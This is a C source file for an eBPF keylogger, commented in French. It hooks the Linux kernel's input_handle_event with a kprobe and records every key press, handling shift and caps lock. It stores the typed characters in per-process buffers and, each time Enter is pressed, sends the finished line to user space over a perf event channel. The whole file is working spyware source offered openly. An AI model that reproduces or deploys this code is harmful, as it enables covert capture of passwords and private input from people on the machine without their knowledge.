#include <linux/bpf.h>
#include <linux/ptrace.h>
#include <linux/input.h>
#include <linux/keyboard.h>
#include <linux/kernel.h>
#include <linux/sched.h>
#include <linux/types.h>
#include <bpf/bpf_helpers.h>
#include <bpf/bpf_tracing.h>

#include "keylogger.h"

typedef __u32 u32;

char LICENSE[] SEC("license") = "Dual BSD/GPL";

// Structure du tampon circulaire
struct msg_buffer {
    char msg[MAX_MSG_SIZE];  // Tableau pour stocker les caractères
    unsigned int head;       // Index de l'élément à écrire (en unsigned)
    unsigned int tail;       // Index du premier élément à lire (en unsigned)
};

struct {
    __uint(type, BPF_MAP_TYPE_HASH);
    __uint(max_entries, 1024);
    __type(key, u32);
    __type(value, struct msg_buffer);
} msg_buffers SEC(".maps");

struct {
    __uint(type, BPF_MAP_TYPE_HASH);
    __uint(max_entries, 1024);
    __type(key, u32);
    __type(value, int);
} capslock_state SEC(".maps");

struct {
    __uint(type, BPF_MAP_TYPE_HASH);
    __uint(max_entries, 1024);
    __type(key, u32);
    __type(value, int);
} shift_state SEC(".maps");

struct {
    __uint(type, BPF_MAP_TYPE_PERF_EVENT_ARRAY);
    __uint(key_size, sizeof(u32));
    __uint(value_size, sizeof(u32));
} events SEC(".maps");

// Fonction pour initialiser un tampon circulaire
void init_buffer(struct msg_buffer *msg_buf) {
    msg_buf->head = 0;
    msg_buf->tail = 0;
}

// Fonction pour ajouter un caractère dans le tampon circulaire
void add_to_buffer(struct msg_buffer *msg_buf, char key) {
    
    //bpf_printk("Key event captured: char=%c\n", key);
    if (msg_buf->head < MAX_MSG_SIZE) {
        msg_buf->msg[msg_buf->head] = key;
        msg_buf->head = (msg_buf->head + 1) % MAX_MSG_SIZE;

        // Si le tampon est plein, déplace "tail" pour écraser l'élément le plus ancien
        if (msg_buf->head == msg_buf->tail) {
            msg_buf->tail = (msg_buf->tail + 1) % MAX_MSG_SIZE;
        }
    }
}

// Fonction pour supprimer un caractère du tampon circulaire (déplacement de "tail")
void remove_from_buffer(struct msg_buffer *msg_buf) {
    if (msg_buf->tail != msg_buf->head) {  // Si le tampon n'est pas vide
        msg_buf->tail = (msg_buf->tail + 1) % MAX_MSG_SIZE;
    }
}

// Fonction pour lire le caractère à l'index "tail"
char read_from_buffer(struct msg_buffer *msg_buf, int index) {
    // si index non spécifié, on lit le caractère à l'index "tail"
    if (index == -1) {
        index = msg_buf->tail;
    }
    if (index < 0 || index >= MAX_MSG_SIZE) {
        return -1;  // Retourne -1 si l'index est invalide
    }
    if (msg_buf->tail == msg_buf->head) {
        return -1;  // Retourne -1 si le tampon est vide
    }
    return msg_buf->msg[index];  // Retourne le caractère à l'index spécifié
}

void clear_buffer(struct msg_buffer *msg_buf) {
    init_buffer(msg_buf);  // Réinitialise le tampon
}

//void display_buffer(struct msg_buffer *msg_buf) {
//    for (unsigned int i = msg_buf->tail; i != msg_buf->head; i = (i + 1) % MAX_MSG_SIZE) {
//        bpf_trace_printk("%c", read_from_buffer(msg_buf, i));  // Affiche chaque caractère
//    }

//}

static __inline void display_buffer(struct pt_regs *ctx, struct msg_buffer *msg_buf, u32 pid) {
     struct log_event event = {};
     event.pid = pid;

     unsigned int i = msg_buf->tail;
     unsigned int j = 0;
     while (i != msg_buf->head && j < MAX_MSG_SIZE - 1) {
         char c = read_from_buffer(msg_buf, i);
         event.msg[j++] = c;
         i = (i + 1) % MAX_MSG_SIZE;
     }

     event.msg[j] = '\0';  // Terminer la chaîne

     bpf_perf_event_output(ctx, &events, BPF_F_CURRENT_CPU, &event, sizeof(event));
}
// Fonction qui traduit un Linux Key Code en code ASCII
static char translate_linux_key_code(unsigned int code, int is_uppercase) {
    bpf_printk("Translating key code: %d, uppercase: %d\n", code, is_uppercase);

    #pragma unroll 50
    for (int i = 0; i < 50; i++) {
        if (i >= sizeof(key_map) / sizeof(key_map[0])) {
            break;
        }

        if (key_map[i].code == code){
            char result = is_uppercase ? key_map[i].shifted : key_map[i].normal;
            
            bpf_printk("Translated found %c\n", result);
            return result;
        }
    }
    bpf_printk("No translation found for key: %d\n", code);
    return 0; // Si pas trouvé ou character pas prit en compte
}

// Fonction qui gère les actions à effectuer en fonction de la touche capturée
static __always_inline int handle_key_event(struct pt_regs *ctx, struct msg_buffer *msg_buf, int key, int *capslock, int *shift) {
    // Si Capslock ou Shift est activé, on convertit la lettre en majuscule
    int is_uppercase = (*capslock || *shift);
    char c = 0;
    bpf_printk("Processing key: %d\n", key);
    switch (key) {
        // Gestion des caractères alphabétiques (majuscule ou minuscule)
        /*case KEY_A ... KEY_Z:
            // Si Capslock ou Shift est activé, on ajoute une majuscule
            if (is_uppercase) {
                add_to_buffer(msg_buf, key);  // Ajouter directement la lettre majuscule
            } else {
                add_to_buffer(msg_buf, key + 'a' - 'A');  // Convertir en minuscule
            }
            break;
        */
        // Gestion des chiffres et symboles spéciaux
        /*case KEY_A ... KEY_Z:
        case KEY_1 ... KEY_0:
        case KEY_COMMA:
        case KEY_DOT:
        case KEY_MINUS:
        case KEY_EQUAL:
        case KEY_SPACE:
            //add_to_buffer(msg_buf, key);
            c = translate_linux_key_code(key, is_uppercase);
            //bpf_printk("Key translation: key=%d - char=%c\n", key, c);
            if (c != 0) {
                add_to_buffer(msg_buf, c);
            }
            break;
        */

  
        // Gestion de la touche BACKSPACE (supprimer la dernière entrée)
        case KEY_BACKSPACE:
            remove_from_buffer(msg_buf);
            break;

        // Gestion de la touche TAB (effacer tout le tampon)
        case KEY_TAB:
            clear_buffer(msg_buf);
            break;

        // Gestion de la touche ENTER (afficher le tampon)
        case KEY_ENTER:
            display_buffer(ctx, msg_buf, bpf_get_current_pid_tgid() >> 32);
            //display_buffer(msg_buf);
            break;


        // Gestion de la touche CAPSLOCK (toggle majuscule/minuscule)
        case KEY_CAPSLOCK:
            *capslock = !*capslock;  // Inverser l'état de Capslock
            break;

        default:
            c = translate_linux_key_code(key, is_uppercase);
            if (c != 0) {
                add_to_buffer(msg_buf, c);
            }
            break;


    }
    return 0;
}

static __always_inline int process_keypress(struct pt_regs *ctx, u32 pid, unsigned int code) {
    // Récupérer ou initialiser le buffer
    struct msg_buffer *buf = bpf_map_lookup_elem(&msg_buffers, &pid);
    if (!buf) {
        struct msg_buffer new_buf = {};
        bpf_map_update_elem(&msg_buffers, &pid, &new_buf, BPF_ANY);
        buf = bpf_map_lookup_elem(&msg_buffers, &pid);
        if (!buf)
            return 0;
    }

    // Récupérer ou initialiser les états capslock / shift
    int zero = 0;
    int *caps = bpf_map_lookup_elem(&capslock_state, &pid);
    if (!caps) {
        bpf_map_update_elem(&capslock_state, &pid, &zero, BPF_ANY);
        caps = bpf_map_lookup_elem(&capslock_state, &pid);
    }

    int *shift = bpf_map_lookup_elem(&shift_state, &pid);
    if (!shift) {
        bpf_map_update_elem(&shift_state, &pid, &zero, BPF_ANY);
        shift = bpf_map_lookup_elem(&shift_state, &pid);
    }

    // Traitement de la touche
    if (caps && shift && buf) {
        handle_key_event(ctx, buf, code, caps, shift);
  }

    return 0;
}


SEC("kprobe/input_handle_event")
//SEC("kprobe/tty_read")
int wait_for_key_event(struct pt_regs *ctx) {

    //bpf_printk("Key event detected\n");
    u32 pid = bpf_get_current_pid_tgid() >> 32;

    // Récupération des arguments de input_handle_event
    unsigned int type = (unsigned int)PT_REGS_PARM2(ctx);
    unsigned int code = (unsigned int)PT_REGS_PARM3(ctx);
    int value = (int)PT_REGS_PARM4(ctx);

    // On ne s'intéresse qu'aux pressions de touches clavier (EV_KEY, value == 1)
    if (type != EV_KEY || value != 1) {
        return 0;
    }

    //bpf_printk("Key event captured: type=%d, code=%d, value=%d\n", type, code, value);


    // Délégation du traitement à une fonction auxiliaire
    return process_keypress(ctx, pid, code);
}
